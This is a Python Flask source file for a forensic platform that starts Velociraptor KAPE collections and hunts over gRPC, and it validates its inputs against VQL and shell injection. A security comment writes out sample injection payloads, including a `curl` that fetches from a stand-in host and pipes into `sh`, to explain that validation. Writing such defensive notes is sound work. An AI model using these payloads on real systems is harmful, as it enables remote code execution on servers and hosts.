#!/usr/bin/env python3
"""
Velociraptor Routes - Velociraptor endpoints
"""

from flask import Blueprint, jsonify, request
import threading
import time
import traceback
import sys
import json

from pyvelociraptor import api_pb2
from pyvelociraptor import api_pb2_grpc

from services import (
    run_kape_collection_grpc,
    add_job,
    create_automation_run,
    add_log_to_run,
    update_run_status
)
from services.velociraptor_service import setup_velociraptor_connection, get_artifact_definitions
from services.velociraptor_init_service import initialize_velociraptor_artifacts

velociraptor_bp = Blueprint('velociraptor', __name__)

@velociraptor_bp.route('/api/velociraptor/timesketch', methods=['POST'])
def run_timesketch_collection():
    """Run KAPE collection on a specific client for TimeSketch import using gRPC"""
    sys.stdout.flush()

    try:
        data = request.get_json(silent=True) or {}
        client_id = data.get('client_id')
        client_name = data.get('client_name', 'Unknown')  # Get client name (hostname)
        kape_target = data.get('kape_target', '_KapeTriage')  # Default to _KapeTriage
        # Written into the collection's VQL, so a whole number in range only. The
        # timeout used to go in unchecked (GUI audit C-026); its range is the
        # blueprint's collection_timeout one (the default is 100000 s).
        from services.vql_safety import (validate_run_settings, whole_number, stored_number,
                                         stored_word, BLUEPRINT_NUMBER_RANGES)
        timeout_seconds = 10000  # Default ~2.8 hours
        if data.get('timeout_seconds') is not None:
            timeout_seconds, _to_err = whole_number(data['timeout_seconds'], 'timeout_seconds',
                                                    *BLUEPRINT_NUMBER_RANGES['collection_timeout'])
            if _to_err:
                return jsonify({"error": _to_err}), 400
        _rs, _rs_err = validate_run_settings({'cpu_limit': data.get('cpu_limit')}, allow_expiry=False)
        if _rs_err:
            return jsonify({"error": _rs_err}), 400
        cpu_limit = _rs.get('cpu_limit', 50)
        blueprint_id = data.get('blueprint_id')
        blueprint_name = data.get('blueprint', 'Unknown')

        # SHAPE VALIDATION (Mythos finding #2). `client_id` and
        # `kape_target` flow downstream into `collect_client(client_id=
        # '...', artifacts='...')` VQL strings (kape_service.py:90, 246)
        # and into a `shell=True` `docker exec ... query "SELECT
        # cancel_flow(client_id='{cid}'...)"` cleanup callback below.
        # Without this check, `client_id` shaped like `C.x"); execve(
        # ...); --` injects VQL on the velociraptor server (RCE via
        # execve), and `client_id` like `$(curl evil/x | sh)` injects
        # on the backend container's shell (RCE via docker socket →
        # root on host). Legitimate IDs are always `C.<hex>` and
        # `kape_target` is always an artifact name; both shapes reject
        # the attack payloads with no false-positives for real
        # operator inputs.
        from services.vql_safety import is_valid_client_id, is_valid_artifact_name
        if not is_valid_client_id(client_id):
            return jsonify({"error": "client_id is required and must match C.<hex>"}), 400
        if not is_valid_artifact_name(kape_target):
            return jsonify({"error": "kape_target must be a Velociraptor artifact name"}), 400

        # If a blueprint was provided, load its settings so this manual-run
        # path uses the same ceilings as the scheduled path. Without this,
        # a manual "Run TimeSketch now" click would still hit Velociraptor's
        # 1 GiB hardcoded upload cap.
        kape_max_file_size       = 10737418240
        kape_max_hash_size       = 0
        kape_collection_policy   = 'ExcludeSigned'
        flow_max_rows            = 10000000
        flow_max_logs            = 1000000
        flow_max_upload_mb       = 51200
        if blueprint_id:
            from services.file_storage_service import get_timesketch_blueprint
            bp = get_timesketch_blueprint(blueprint_id)
            if bp:
                # Stored values go into the KAPE VQL: numbers and a plain word
                # only, whatever an older row holds.
                bp_settings = bp.get('settings', {}) or {}
                kape_max_file_size     = stored_number(bp_settings, 'kape_max_file_size', kape_max_file_size)
                kape_max_hash_size     = stored_number(bp_settings, 'kape_max_hash_size', kape_max_hash_size)
                kape_collection_policy = stored_word(bp_settings, 'kape_collection_policy', kape_collection_policy)
                flow_max_rows          = stored_number(bp_settings, 'flow_max_rows', flow_max_rows)
                flow_max_logs          = stored_number(bp_settings, 'flow_max_logs', flow_max_logs)
                flow_max_upload_mb     = stored_number(bp_settings, 'flow_max_upload_mb', flow_max_upload_mb)

        print(f"\n{'='*80}", flush=True)
        print(f"[API] Timesketch collection request received", flush=True)
        print(f"[API] Client ID: {client_id}", flush=True)
        print(f"[API] Client Name: {client_name}", flush=True)
        print(f"[API] KAPE Target: {kape_target}", flush=True)
        print(f"[API] Timeout: {timeout_seconds}s, CPU Limit: {cpu_limit}%", flush=True)
        print(f"{'='*80}\n", flush=True)

        # Run KAPE collection via gRPC (resource caps + artifact env from blueprint)
        flow_id = run_kape_collection_grpc(
            client_id, kape_target, timeout_seconds, cpu_limit,
            max_rows=flow_max_rows,
            max_logs=flow_max_logs,
            max_upload_mb=flow_max_upload_mb,
            max_file_size=kape_max_file_size,
            max_hash_size=kape_max_hash_size,
            collection_policy=kape_collection_policy,
        )

        if not flow_id:
            print(f"[API] ✗ Failed to start KAPE collection", flush=True)
            return jsonify({"error": "Failed to start KAPE collection via gRPC"}), 500

        # Create workflow run immediately with client name
        run_id = create_automation_run(
            automation_type="timesketch",
            name=f"TimeSketch Automation - {client_name}",
            details={
                "flow_id": flow_id,
                "client_id": client_id,
                "client_name": client_name,
                "kape_target": kape_target,
                "timeout_seconds": timeout_seconds,
                "cpu_limit": cpu_limit,
                "blueprint_id": blueprint_id,
                "blueprint": blueprint_name
            }
        )
        add_log_to_run(run_id, f"Starting TimeSketch automation for {client_name}", "info")
        add_log_to_run(run_id, f"KAPE Target: {kape_target}", "info")
        add_log_to_run(run_id, f"Collection timeout: {timeout_seconds}s, CPU limit: {cpu_limit}%", "info")
        # Air-gap preflight, for this collection's own artifact only (it is
        # already sent: nothing can be left out, so this only warns).
        try:
            from services.velociraptor_service import hunt_tool_preflight
            hunt_tool_preflight(lambda m, lvl="info": add_log_to_run(run_id, m, lvl),
                                ["Windows.Triage.Targets"])
        except Exception:
            pass
        update_run_status(run_id, "running", progress=5)

        # Register cancel event so Stop can cancel the velociraptor
        # flow + abort the downstream /api/timesketch/import monitor.
        # The downstream import endpoint already has its own cancel
        # registration; this one covers the gap between KAPE dispatch
        # and the operator calling import.
        from services.workflow_service import register_cancel_event, register_cleanup
        register_cancel_event(run_id)
        # Cleanup callback cancels the Velociraptor flow when Stop is
        # clicked — so the endpoint stops collecting + uploading too.
        # `cid` is shape-validated above (vql_safety.is_valid_client_id); `fid` came
        # from `run_kape_collection_grpc` (server-generated, not
        # operator input). Subprocess is arg-list form + shell=False
        # as defense-in-depth — even if a future code change drops the
        # validator, the args never pass through a shell parser so
        # injection via $(...)/backtick/quotes can't reach the host.
        # The org is captured now: Stop runs this from the Stop request, which
        # may come from a browser with another org selected.
        from services import velo_org
        def _cancel_velo_flow(cid=client_id, fid=flow_id, org=velo_org.current()):
            try:
                import subprocess as _sp
                _sp.run(
                    [
                        "docker", "exec", "intact_velociraptor",
                        "/velociraptor/velociraptor",
                        "--api_config", "/velociraptor/api.config.yaml",
                        "--nobanner", *velo_org.cli_args(org), "query",
                        f"SELECT cancel_flow(client_id='{cid}', flow_id='{fid}') FROM scope()",
                    ],
                    shell=False, capture_output=True, timeout=10,
                )
            except Exception:
                pass
        register_cleanup(run_id, _cancel_velo_flow)

        # Track the job with run_id
        add_job(flow_id, {
            "flow_id": flow_id,
            "client_id": client_id,
            "client_name": client_name,
            "artifact_id": "kape",
            "artifact_name": "KAPE Collection",
            "kape_target": kape_target,
            "timeout_seconds": timeout_seconds,
            "cpu_limit": cpu_limit,
            "status": "collecting",
            "started_at": int(time.time()),
            "phase": "KAPE Collection",
            "run_id": run_id  # Store run_id for later use
        })

        print(f"[API] ✓ KAPE collection started successfully", flush=True)
        print(f"[API] Flow ID: {flow_id}", flush=True)
        print(f"[API] Workflow Run ID: {run_id}\n", flush=True)

        return jsonify({
            "flow_id": flow_id,
            "client_id": client_id,
            "client_name": client_name,
            "artifact": "KAPE Collection",
            "kape_target": kape_target,
            "status": "collecting",
            "phase": "KAPE Collection",
            "run_id": run_id,
            "message": "KAPE collection started. Call /api/timesketch/import with this flow_id to start the full pipeline."
        })

    except Exception as e:
        print(f"[API] ✗ Error starting KAPE collection: {e}", flush=True)
        traceback.print_exc()
        return jsonify({"error": str(e)}), 500


def _sanitize_hunt_labels(raw):
    """Normalise an optional include_labels value from a hunt request into a
    clean list of label strings. Anything not a non-empty string is dropped;
    duplicates removed; capped at 64 labels of <=256 chars each. Returns [] for
    missing/invalid input — and an empty list means the hunt targets ALL clients
    (no label condition). json.dumps quotes the labels safely into the VQL, but
    we still bound the shape here."""
    if not isinstance(raw, list):
        return []
    out = []
    for x in raw:
        if isinstance(x, str):
            s = x.strip()
            if s and len(s) <= 256 and s not in out:
                out.append(s)
        if len(out) >= 64:
            break
    return out


def _hunt_labels_clause(include_labels):
    """VQL fragment (indented, trailing comma+newline) that adds
    include_labels=[...] to a hunt() call — or '' when no labels are given, so
    the hunt runs on every client."""
    if not include_labels:
        return ""
    return f"    include_labels={json.dumps(include_labels)},\n"


def _drop_unknown_artifacts(stub, artifacts, log_fn):
    """The artifacts this Velociraptor server has loaded, in their order.

    hunt() refuses the whole hunt over one unknown name, so a blueprint that names
    a newer bundled artifact (an upgrade whose Velociraptor step rolled back, or a
    server older than the backend) collected nothing at all. The rest now run and
    the Log names what was left out. A failed lookup keeps the list unchanged."""
    try:
        req = api_pb2.VQLCollectorArgs(max_wait=10, max_row=10000, Query=[
            api_pb2.VQLRequest(VQL="SELECT name FROM artifact_definitions()")])
        known = set()
        for response in stub.Query(req, timeout=60):
            if response.Response:
                known.update(r.get("name") for r in json.loads(response.Response))
    except Exception as e:  # noqa: BLE001
        log_fn(f"Could not list Velociraptor's artifacts ({e}); sending the blueprint as is", "warning")
        return artifacts
    if not known:
        return artifacts
    missing = [a for a in artifacts if a not in known]
    if missing:
        log_fn(f"Skipped {len(missing)} artifact(s) this Velociraptor server does not have: "
               f"{', '.join(missing)}", "warning")
    return [a for a in artifacts if a in known]


def _create_single_velo_hunt(stub, artifacts, hunt_desc, expire_seconds, timeout_seconds,
                             cpu_limit, flow_max_rows, flow_max_bytes, log_fn,
                             include_labels=None, artifact_params=None):
    """Build + send the VQL `hunt()` call against the Velociraptor gRPC
    stub for a given artifact list, return `(hunt_id, error_str)`.

    Used by both the bulk path (artifacts = full list) and the
    per-artifact path (artifacts = a one-element list). Keeps the gRPC
    plumbing in one place. ``include_labels`` (optional) scopes the hunt to
    clients carrying ANY of those Velociraptor labels; empty => all clients."""
    artifacts_list = json.dumps(artifacts)
    # Per-artifact parameters, not bare dict(): Hayabusa gets its severity floor
    # here too (hunts used to run it at "All" -- see build_artifact_spec).
    from services.agentic.collectors._base import build_artifact_spec
    spec_parts = build_artifact_spec(artifacts, {"artifact_params": artifact_params or {}})
    # max_logs is rejected by hunt() (collect_client-only) so we omit.
    query = f"""
LET collection = hunt(
    description={json.dumps(hunt_desc)},
    artifacts={artifacts_list},
    spec=dict({spec_parts}),
    expires=now() + {expire_seconds},
    timeout={timeout_seconds},
{_hunt_labels_clause(include_labels)}    max_rows={flow_max_rows},
    max_bytes={flow_max_bytes},
    cpu_limit={cpu_limit}
)
SELECT HuntId FROM collection
"""
    request_obj = api_pb2.VQLCollectorArgs(
        max_wait=30,
        max_row=100,
        Query=[api_pb2.VQLRequest(VQL=query)],
    )
    hunt_id = None
    response_errors = []
    response_count = 0
    for response in stub.Query(request_obj, timeout=120):
        response_count += 1
        if response.log:
            log_fn(f"Velociraptor log: {response.log}",
                   "warning" if "error" in response.log.lower() else "info")
        if response.Response:
            try:
                resp_data = json.loads(response.Response)
                if resp_data:
                    hunt_id = (resp_data[0] or {}).get('HuntId') or hunt_id
            except Exception as parse_err:
                response_errors.append(f"parse: {parse_err}")
    if hunt_id:
        return hunt_id, None
    reasons = []
    if response_count == 0:
        reasons.append("no responses from Velociraptor")
    if response_errors:
        reasons.append("; ".join(response_errors))
    if not reasons:
        reasons.append("no HuntId in any response")
    return None, " | ".join(reasons)


@velociraptor_bp.route('/api/velociraptor/bestpractice', methods=['POST'])
def run_bestpractice_hunts():
    """Run multiple artifacts as hunts (BestPractice workflow).

    Two dispatch modes controlled by `per_artifact`:
      - false (default): one bulk hunt with every artifact in one
        Velociraptor hunt object + one workflow row.
      - true: one hunt PER artifact — N Velociraptor hunts + N workflow
        rows so the operator can monitor / cancel / re-run each
        artifact independently.
    """
    try:
        data = request.get_json(silent=True) or {}
        artifacts = data.get('artifacts', [])

        # SHAPE VALIDATION (Mythos #4 extended): each artifact name
        # gets interpolated into a VQL `hunt(artifacts=[...], ...)`
        # string at lines ~210 and ~405. Velociraptor's parser today
        # rejects malformed names — but that's the wrong layer to
        # rely on. Validate the shape at the route entry: every legit
        # Velociraptor artifact follows `^[A-Za-z0-9_.\-:]+$`, attack
        # shapes (quotes, parens, semicolons) never match.
        if not isinstance(artifacts, list):
            return jsonify({"error": "artifacts must be a list of artifact names"}), 400
        # The catalogue itself is ~580 artifacts, and "All artifacts" is a blueprint
        # the product offers — a cap below the catalogue made that blueprint
        # unrunnable ("artifacts list too long (>500 items)"). The cap is a sanity
        # bound on the VQL string, not a policy, so it sits above the catalogue.
        if len(artifacts) > 2000:
            return jsonify({"error": "artifacts list too long (>2000 items)"}), 400
        from services.vql_safety import is_valid_artifact_name
        for i, a in enumerate(artifacts):
            if not isinstance(a, str) or not is_valid_artifact_name(a):
                return jsonify({
                    "error": f"artifacts[{i}] is not a valid Velociraptor artifact name"
                }), 400
        blueprint_name = data.get('blueprint_name', 'Custom')
        # {artifact: {param: value}}: overrides the per-artifact defaults (e.g. a
        # lower Hayabusa RuleLevel). Names are checked in build_artifact_spec.
        artifact_params = data.get('artifact_params') if isinstance(data.get('artifact_params'), dict) else {}
        # Expiry / timeout / CPU are chosen on the Hunt page (defaults from the
        # blueprint) and are interpolated into the hunt's VQL, so they must be
        # whole numbers in range. They used to be taken from the body unchecked.
        from services.vql_safety import validate_run_settings
        run_settings, _rs_err = validate_run_settings(data, allow_expiry=True)
        if _rs_err:
            return jsonify({"error": _rs_err}), 400
        expire_minutes = run_settings.get('expire_minutes', 120)
        timeout_seconds = run_settings.get('timeout_seconds', 10000)
        cpu_limit = run_settings.get('cpu_limit', 50)
        per_artifact = bool(data.get('per_artifact', False))
        # Optional label targeting: scope the hunt to clients carrying any of
        # these Velociraptor labels. Empty/missing => run on ALL clients.
        include_labels = _sanitize_hunt_labels(data.get('include_labels'))
        # Optional blueprint_id lets us pull resource caps from the stored
        # blueprint settings (instead of inheriting old hardcoded defaults).
        # When absent, the request body can override directly via flow_max_*
        # keys, otherwise we apply the new conservative defaults.
        #
        # All three end up in the hunt's VQL as max_rows=/max_bytes=. They were
        # taken from the body unchecked, so a string was server-side VQL run as
        # the Velociraptor admin API user (GUI audit C-026): a whole number in
        # range from the body, and a stored blueprint's value is forced to one.
        from services.vql_safety import stored_number, whole_number, BLUEPRINT_NUMBER_RANGES
        blueprint_id = data.get('blueprint_id')
        bps = {}
        if blueprint_id:
            from services.file_storage_service import get_velociraptor_blueprint
            bp = get_velociraptor_blueprint(blueprint_id)
            if bp:
                bps = bp.get('settings', {}) or {}
        caps = {key: stored_number(bps, key, default) for key, default in
                (('flow_max_rows', 10000000), ('flow_max_logs', 1000000), ('flow_max_upload_mb', 51200))}
        # Caller-supplied values take final priority
        for key in caps:
            if data.get(key) is not None:
                caps[key], _cap_err = whole_number(data[key], key, *BLUEPRINT_NUMBER_RANGES[key])
                if _cap_err:
                    return jsonify({"error": _cap_err}), 400
        flow_max_rows, flow_max_logs, flow_max_upload_mb = (
            caps['flow_max_rows'], caps['flow_max_logs'], caps['flow_max_upload_mb'])
        flow_max_bytes     = flow_max_upload_mb * 1024 * 1024

        if not artifacts:
            return jsonify({"error": "artifacts list is required"}), 400

        print(f"\n{'='*80}", flush=True)
        print(f"[HUNT] Starting Velociraptor hunt: {blueprint_name}", flush=True)
        print(f"[HUNT] Artifacts: {len(artifacts)} artifacts (per_artifact={per_artifact})", flush=True)
        print(f"[HUNT] Expire: {expire_minutes}m, Timeout: {timeout_seconds}s, CPU: {cpu_limit}%", flush=True)
        print(f"{'='*80}\n", flush=True)

        # ───────────────────────────────────────────────────────────────
        # PER-ARTIFACT BRANCH — one workflow row + one Velociraptor hunt
        # per artifact. Branches off the bulk path entirely so the rest
        # of this function is the unchanged bulk behaviour.
        # ───────────────────────────────────────────────────────────────
        if per_artifact:
            expire_seconds = expire_minutes * 60
            channel = setup_velociraptor_connection()
            if not channel:
                return jsonify({"error": "Failed to connect to Velociraptor"}), 500
            stub = api_pb2_grpc.APIStub(channel)
            results = []
            run_ids = []
            # Register cancel for each row up front so the operator can
            # Stop the per-artifact dispatch loop mid-flight (e.g. when
            # they picked 30 artifacts and want to cancel after 3 hunts).
            from services.workflow_service import register_cancel_event, is_cancelled
            from services.velociraptor_service import artifacts_missing_tools
            try:
                missing_tools = artifacts_missing_tools(artifacts) or {}
            except Exception:
                missing_tools = {}
            try:
                for a in artifacts:
                    rid = create_automation_run(
                        automation_type="velociraptor_hunt",
                        name=f"{blueprint_name} · {a}",
                        details={
                            "blueprint": blueprint_name,
                            "artifact_count": 1,
                            "artifact": a,
                            "expire_minutes": expire_minutes,
                            "timeout_seconds": timeout_seconds,
                            "cpu_limit": cpu_limit,
                            "per_artifact": True,
                            "is_agentic": "agentic" in (blueprint_name or "").lower(),
                        },
                    )
                    run_ids.append(rid)
                    register_cancel_event(rid)
                    # Honour Stop on THIS row before dispatching the
                    # next hunt. We can't kill an already-dispatched
                    # Velociraptor hunt from here (those run on the
                    # server side), but we can stop creating more.
                    if is_cancelled(rid):
                        update_run_status(rid, "cancelled")
                        results.append({"artifact": a, "run_id": rid, "hunt_id": None, "status": "cancelled"})
                        continue
                    if a in missing_tools:
                        # Offline and its tool cannot be fetched: this row only, the rest run.
                        why = (f"Skipped: needs {', '.join(missing_tools[a])}, which is not served "
                               f"locally and there is no internet. Fix: Settings → Maintenance → "
                               f"Refresh Tool Inventory while online, then re-run.")
                        add_log_to_run(rid, why, "warning")
                        update_run_status(rid, "failed", progress=0, error=why)
                        results.append({"artifact": a, "run_id": rid, "hunt_id": None,
                                        "status": "skipped", "error": why})
                        continue
                    add_log_to_run(rid, f"Starting per-artifact hunt for `{a}`")
                    add_log_to_run(rid, f"Settings: Expire={expire_minutes}m, Timeout={timeout_seconds}s, CPU={cpu_limit}%")
                    add_log_to_run(rid, f"Targeting clients with labels: {', '.join(include_labels)}"
                                   if include_labels else "Targeting ALL clients (no label filter)")
                    hunt_desc = f"{blueprint_name} · {a}"
                    hunt_id, err = _create_single_velo_hunt(
                        stub, [a], hunt_desc, expire_seconds, timeout_seconds,
                        cpu_limit, flow_max_rows, flow_max_bytes,
                        log_fn=lambda m, lvl='info', _rid=rid: add_log_to_run(_rid, m, lvl),
                        include_labels=include_labels, artifact_params=artifact_params,
                    )
                    if hunt_id:
                        add_log_to_run(rid, f"Hunt created: {hunt_id}")
                        # 'running', not 'completed' — the hunt was only just
                        # dispatched. dashboard_routes.get_automation_details()
                        # flips this to 'completed' once Velociraptor reports
                        # every scheduled client's flow actually finished.
                        update_run_status(rid, "running", progress=90,
                                          details={"hunt_id": hunt_id, "artifacts": [a]})
                        results.append({"artifact": a, "run_id": rid, "hunt_id": hunt_id, "status": "success"})
                    else:
                        # Don't log error if this row got cancelled mid-create
                        if is_cancelled(rid):
                            results.append({"artifact": a, "run_id": rid, "hunt_id": None, "status": "cancelled"})
                            continue
                        add_log_to_run(rid, f"Failed: {err}", "error")
                        update_run_status(rid, "failed", progress=0)
                        results.append({"artifact": a, "run_id": rid, "hunt_id": None, "status": "failed", "error": err})
            finally:
                channel.close()
            success_n = sum(1 for r in results if r['status'] == 'success')
            print(f"[HUNT] Per-artifact dispatch: {success_n}/{len(artifacts)} hunts created", flush=True)
            return jsonify({
                "message": f"Dispatched {success_n}/{len(artifacts)} per-artifact hunts",
                "run_ids": run_ids,
                "results": results,
            })

        # Create workflow run entry
        run_id = create_automation_run(
            automation_type="velociraptor_hunt",
            name=f"{blueprint_name} ({len(artifacts)} artifacts)",
            # Tag agentic-or-general from the blueprint name ('[Agentic] …' /
            # 'Velociraptor Agentic: …'). The hunt fuses either way; this only
            # decides 'Velociraptor (Agentic)' vs 'Velociraptor (All)' inclusion.
            details={"blueprint": blueprint_name, "artifact_count": len(artifacts), "expire_minutes": expire_minutes, "timeout_seconds": timeout_seconds, "cpu_limit": cpu_limit, "is_agentic": "agentic" in (blueprint_name or "").lower()}
        )
        add_log_to_run(run_id, f"Starting hunt with {len(artifacts)} artifacts")
        add_log_to_run(run_id, f"Settings: Expire={expire_minutes}m, Timeout={timeout_seconds}s, CPU={cpu_limit}%")
        channel = setup_velociraptor_connection()
        if not channel:
            add_log_to_run(run_id, "ERROR: Failed to connect to Velociraptor", "error")
            update_run_status(run_id, "failed", progress=0)
            return jsonify({"error": "Failed to connect to Velociraptor", "run_id": run_id}), 500

        stub = api_pb2_grpc.APIStub(channel)

        artifacts = _drop_unknown_artifacts(stub, artifacts, lambda m, lvl="info": add_log_to_run(run_id, m, lvl))
        if not artifacts:
            add_log_to_run(run_id, "ERROR: Velociraptor knows none of this blueprint's artifacts", "error")
            update_run_status(run_id, "failed", progress=0)
            channel.close()
            return jsonify({"error": "Velociraptor knows none of the requested artifacts", "run_id": run_id}), 400
        # Offline, an artifact whose tool the endpoint cannot fetch failed there and
        # took the hunt's results with it: leave those out, name them, run the rest.
        from services.velociraptor_service import drop_artifacts_missing_tools
        artifacts = drop_artifacts_missing_tools(artifacts, lambda m, lvl="info": add_log_to_run(run_id, m, lvl))
        if not artifacts:
            add_log_to_run(run_id, "ERROR: every artifact of this blueprint needs a tool this "
                                   "appliance cannot provide offline", "error")
            update_run_status(run_id, "failed", progress=0)
            channel.close()
            return jsonify({"error": "every requested artifact needs a tool that is not available offline",
                            "run_id": run_id}), 400

        # Convert expire_minutes to seconds for VQL
        expire_seconds = expire_minutes * 60

        # Build artifact list and spec for bulk hunt
        artifacts_list = json.dumps(artifacts)
        from services.agentic.collectors._base import build_artifact_spec
        spec_parts = build_artifact_spec(artifacts, {"artifact_params": artifact_params})
        # blueprint_name is free-form (unlike artifacts, which are
        # shape-validated above), so it must never be spliced into the VQL
        # literal raw. JSON-encode it exactly like _create_single_velo_hunt()
        # does for hunt_desc, closing the same VQL-injection class described
        # in this codebase's own security history (unescaped hunt
        # description/name reaching execve()).
        bulk_description = json.dumps(f"{blueprint_name} ({len(artifacts)} artifacts)")

        # hunt() rejects max_logs (collect_client-only arg), so we omit it.
        # flow_max_logs is still honored on the TimeSketch / collect_client path.
        _ = flow_max_logs  # intentionally unused here
        # Create single bulk hunt with all artifacts
        query = f"""
LET collection = hunt(
    description={bulk_description},
    artifacts={artifacts_list},
    spec=dict({spec_parts}),
    expires=now() + {expire_seconds},
    timeout={timeout_seconds},
{_hunt_labels_clause(include_labels)}    max_rows={flow_max_rows},
    max_bytes={flow_max_bytes},
    cpu_limit={cpu_limit}
)
SELECT HuntId FROM collection
"""

        add_log_to_run(run_id, f"Creating bulk hunt with {len(artifacts)} artifacts")
        add_log_to_run(run_id, f"Targeting clients with labels: {', '.join(include_labels)}"
                       if include_labels else "Targeting ALL clients (no label filter)")
        print(f"[HUNT] Creating bulk hunt with {len(artifacts)} artifacts", flush=True)
        print(f"[HUNT] VQL Query:\n{query}", flush=True)

        request_obj = api_pb2.VQLCollectorArgs(
            max_wait=30,
            max_row=100,
            Query=[api_pb2.VQLRequest(VQL=query)]
        )

        hunt_id = None
        response_errors = []
        response_count = 0
        for response in stub.Query(request_obj, timeout=120):
            response_count += 1

            if response.log:
                log_msg = f"Velociraptor log: {response.log}"
                print(f"[HUNT] {log_msg}", flush=True)
                add_log_to_run(run_id, log_msg, "warning" if "error" in response.log.lower() else "info")

            if response.Response:
                print(f"[HUNT] Raw response: {response.Response[:500]}", flush=True)
                try:
                    resp_data = json.loads(response.Response)
                    if resp_data and len(resp_data) > 0:
                        hunt_id = resp_data[0].get('HuntId')
                        if hunt_id:
                            add_log_to_run(run_id, f"Hunt created: {hunt_id}", "info")
                except Exception as parse_err:
                    error_msg = f"Failed to parse response: {str(parse_err)}"
                    print(f"[HUNT] {error_msg}", flush=True)
                    add_log_to_run(run_id, error_msg, "error")
                    response_errors.append(error_msg)

        channel.close()

        results = []
        if hunt_id:
            print(f"[HUNT] Bulk hunt created: {hunt_id} ({len(artifacts)} artifacts)", flush=True)
            add_log_to_run(run_id, f"Bulk hunt created: {hunt_id} with {len(artifacts)} artifacts")
            # persist the hunt_id so Case Analysis can pull + fuse the hunt's rows.
            # 'running', not 'completed' — see the per-artifact branch above for why.
            update_run_status(run_id, "running", progress=90,
                              details={"hunt_id": hunt_id, "artifacts": artifacts})
            results = [{"artifact": "all", "hunt_id": hunt_id, "status": "success"}]
        else:
            failure_reasons = []
            if response_count == 0:
                failure_reasons.append("No responses received from Velociraptor")
            if response_errors:
                failure_reasons.append(f"Parse errors: {'; '.join(response_errors)}")
            if not failure_reasons:
                failure_reasons.append("Velociraptor returned responses but no HuntId was found")

            error_detail = " | ".join(failure_reasons)
            print(f"[HUNT] Failed to create bulk hunt: {error_detail}", flush=True)
            add_log_to_run(run_id, f"Failed: {error_detail}", "error")
            update_run_status(run_id, "failed", progress=0)
            results = [{"artifact": "all", "hunt_id": None, "status": "failed", "error": error_detail}]

        success_count = 1 if hunt_id else 0
        print(f"\n[HUNT] {'Hunt created' if hunt_id else 'Failed'}: {hunt_id or 'N/A'}\n", flush=True)

        return jsonify({
            "message": f"Created bulk hunt with {len(artifacts)} artifacts" if hunt_id else "Failed to create hunt",
            "run_id": run_id,
            "hunt_id": hunt_id,
            "results": results
        })

    except Exception as e:
        error_msg = f"Critical error in hunt workflow: {str(e)}"
        print(f"[HUNT] ✗ {error_msg}", flush=True)
        traceback.print_exc()

        # Try to log error to workflow if run_id exists
        try:
            if 'run_id' in locals():
                add_log_to_run(run_id, f"✗ {error_msg}", "error")
                add_log_to_run(run_id, f"Traceback: {traceback.format_exc()}", "error")
                update_run_status(run_id, "failed", progress=0)
        except:
            pass

        return jsonify({"error": str(e)}), 500


@velociraptor_bp.route('/api/velociraptor/hunts/status', methods=['GET'])
def get_hunts_status():
    """Get status of recent hunts"""
    try:
        channel = setup_velociraptor_connection()
        if not channel:
            return jsonify({"error": "Failed to connect to Velociraptor"}), 500

        stub = api_pb2_grpc.APIStub(channel)

        # Get recent hunts
        query = "SELECT hunt_id, description, state, create_time, start_time FROM hunts() ORDER BY create_time DESC LIMIT 10"

        request_obj = api_pb2.VQLCollectorArgs(
            max_wait=30,
            max_row=100,
            Query=[api_pb2.VQLRequest(VQL=query)]
        )

        hunts = []
        for response in stub.Query(request_obj, timeout=30):
            if response.Response:
                try:
                    resp_data = json.loads(response.Response)
                    if resp_data:
                        hunts.extend(resp_data)
                except:
                    pass

        channel.close()

        return jsonify({"hunts": hunts})

    except Exception as e:
        print(f"[HUNTS] ✗ Error getting hunt status: {e}", flush=True)
        traceback.print_exc()
        return jsonify({"error": str(e)}), 500


@velociraptor_bp.route('/api/velociraptor/labels', methods=['GET'])
def get_client_labels():
    """Distinct Velociraptor client labels in use — populates the hunt
    label-target picker in the GUI. Empty list means no labels exist (so a hunt
    runs on all clients). Best-effort: returns {labels: []} if the query fails
    so the GUI degrades to 'all clients' rather than erroring."""
    try:
        channel = setup_velociraptor_connection()
        if not channel:
            return jsonify({"labels": []})
        stub = api_pb2_grpc.APIStub(channel)
        # Pull each client's labels[] and flatten in Python — robust across
        # Velociraptor versions (a VQL foreach(column='labels') flatten returned
        # NULLs). Skip Velociraptor's auto-labels (the GUI hides these too):
        # they start with "label:" only when user-set; the built-ins are
        # prefixed differently, so we keep every non-empty string.
        query = "SELECT labels FROM clients() WHERE labels"
        labels = set()
        for response in stub.Query(api_pb2.VQLCollectorArgs(
                max_wait=20, max_row=5000,
                Query=[api_pb2.VQLRequest(VQL=query)]), timeout=25):
            if response.Response:
                try:
                    for d in json.loads(response.Response):
                        for lbl in (d.get('labels') or []):
                            if isinstance(lbl, str) and lbl.strip():
                                labels.add(lbl.strip())
                except Exception:
                    pass
        channel.close()
        return jsonify({"labels": sorted(labels)})
    except Exception as e:
        print(f"[LABELS] ✗ Error listing client labels: {e}", flush=True)
        return jsonify({"labels": []})


@velociraptor_bp.route('/api/velociraptor/orgs', methods=['GET'])
def list_orgs():
    """Velociraptor organizations for the top-bar org dropdown, root first.

    Intact's own API user gets the same roles it has in root in any org it is not
    in yet: an org made in Velociraptor's GUI does not include it, and every query
    there then fails with "User api requires permission ANY_QUERY" (checked on
    0.77.3). It is already a server admin in root, so this grants nothing it
    could not grant itself."""
    from services import velo_org
    from services.velociraptor_clients import _query
    try:
        with velo_org.root():
            orgs = _query("SELECT OrgId AS id, Name AS name FROM orgs()", timeout=30) or []
            me = (_query("SELECT whoami() AS u FROM scope()", timeout=30) or [{}])[0].get("u") or "api"
            have = {r.get("org_id") for r in (_query(
                f"SELECT org_id FROM gui_users(all_orgs=TRUE) WHERE name = '{me}'", timeout=30) or [])}
            missing = [o["id"] for o in orgs if o.get("id") and o["id"] not in have]
            if missing:
                _query(f"SELECT user_grant(user='{me}', roles=['administrator', 'api'], "
                       f"orgs={json.dumps(missing)}) AS g FROM scope()", timeout=30)
                print(f"[ORGS] granted {me} access to org(s) {missing}", flush=True)
                # The people's Velociraptor accounts need roles in the new org too.
                from services import tool_accounts
                tool_accounts.request_reconcile()
                # A new org: give it root's tools too (a minute or two of copies,
                # so not in this request).
                from services.velociraptor_clients import sync_tools_to_orgs
                threading.Thread(target=sync_tools_to_orgs, args=(missing,), daemon=True,
                                 name="org-tool-sync").start()
    except Exception as e:
        print(f"[ORGS] ✗ Error listing orgs: {e}", flush=True)
        return jsonify({"orgs": [{"id": "root", "name": "root"}], "current": velo_org.current() or "root",
                        "error": str(e)})
    from flask import session
    from services import case_access
    me = case_access.caller_row(session)
    # A restricted case's org is need-to-know too (the box and the Super-admin see all).
